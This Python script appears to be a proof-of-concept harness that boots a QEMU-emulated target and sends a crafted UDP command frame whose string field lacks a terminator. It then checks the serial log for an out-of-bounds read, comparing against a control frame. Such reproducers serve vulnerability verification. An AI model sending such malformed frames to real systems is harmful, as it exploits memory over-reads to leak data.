#!/usr/bin/env python3
import hashlib, json, pathlib, re, subprocess, sys, time

POC = pathlib.Path(__file__).resolve().parent
ROOT = POC.parent
RUNTIME = ROOT / 'qemu_runtime.py'
STATE = ROOT / 'qemu_state.json'
ARTIFACT = ROOT / 'poc_qemu_artifacts'
FRAME = bytes.fromhex('1882c000001103344141414141414141414141ffff000000')
assert len(FRAME) == 24 and sum(FRAME[6:]) & 0xff == 0
CONTROL = bytes.fromhex('1882c0000011033241414141414141414141410000000000')
assert len(CONTROL) == 24 and sum(CONTROL[6:]) & 0xff == 0

def runtime(*args, timeout=60):
    return subprocess.run([sys.executable, str(RUNTIME), *args, '--state', str(STATE)], cwd=ROOT,
                          capture_output=True, text=True, timeout=timeout)

def serial_text():
    try:
        st = json.loads(STATE.read_text())
        return (pathlib.Path(st['artifact_dir']) / 'serial.log').read_bytes().decode('latin1')
    except Exception:
        return '__SERIAL_READ_ERROR__'

def main():
    runtime('stop')
    cp = runtime('start', '--manifest', str(ROOT/'qemu_assets/manifest.json'), '--artifact-root', str(ARTIFACT), '--udp-port', '12341', '--timeout', '120', timeout=150)
    if cp.returncode:
        print(cp.stderr, file=sys.stderr); return 1
    try:
        # The matched control must follow the same routing and formatting path but stop at ValStr's NUL.
        import socket
        def send_until(frame, marker):
            deadline = time.monotonic() + 30
            while time.monotonic() < deadline:
                if marker in serial_text():
                    return serial_text()
                with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
                    sock.sendto(frame, ('127.0.0.1', 12341))
                time.sleep(.5)
            raise AssertionError('marker not observed: ' + repr(marker))
        send_until(CONTROL, 'ValStr=AAAAA\r\n')
        text = send_until(FRAME, 'ValStr=AAAAA\xff\xff\r\n')
        assert 'Invalid Msg length' not in text, 'trigger was rejected'
        assert 'SAMPLE_APP 8:' in text, 'trigger event absent'
        print('INFO_LEAK_OR_OVERREAD: ValStr=AAAAA\\xff\\xff (control: ValStr=AAAAA)')
        return 0
    finally:
        runtime('stop', timeout=30)

if __name__ == '__main__':
    raise SystemExit(main())
